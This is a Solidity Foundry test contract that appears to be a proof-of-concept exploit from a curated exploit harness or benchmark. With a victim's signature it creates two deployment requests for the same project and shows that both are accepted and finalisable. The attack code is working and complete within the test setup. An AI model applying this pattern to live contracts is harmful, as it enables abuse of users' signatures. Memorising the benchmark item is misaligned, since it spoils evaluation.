// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_205_L02_r3 is ExhibitHarness {
    function _sign(uint256 pk, bytes32 pid, string memory prop, string memory url)
        private
        view
        returns (bytes memory)
    {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, prop, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        return abi.encodePacked(r, s, v);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        uint256 pk = 0xA11CE;
        address signer = vm.addr(pk);
        address relayer = address(0xBEEF);
        address worker = address(0xCAFE);

        _victim(signer);
        _attacker(relayer);
        _protocol(address(blueprint));

        string memory prop = "base64Proposal";
        string memory url1 = "https://one.example";
        string memory url2 = "https://two.example";

        bytes memory sig1 = _sign(pk, projectId, prop, url1);
        bytes memory sig2 = _sign(pk, projectId, prop, url2);

        vm.startPrank(relayer);
        bytes32 req1 = blueprint.createProjectIDAndDeploymentRequestWithSig(projectId, prop, url1, sig1);

        bool secondOk;
        bytes32 req2;
        try blueprint.createProjectIDAndDeploymentRequestWithSig(projectId, prop, url2, sig2) returns (bytes32 r) {
            secondOk = true;
            req2 = r;
        } catch {
            secondOk = false;
        }
        vm.stopPrank();

        assertTrue(secondOk, "second signed request reverted");
        assertTrue(req1 != req2, "requestID overwritten");

        vm.startPrank(worker);
        bool ok1 = blueprint.submitDeploymentRequest(projectId, req1);
        bool ok2 = blueprint.submitDeploymentRequest(projectId, req2);
        vm.stopPrank();

        assertTrue(ok1 && ok2, "both requests not finalizable");
    }
}
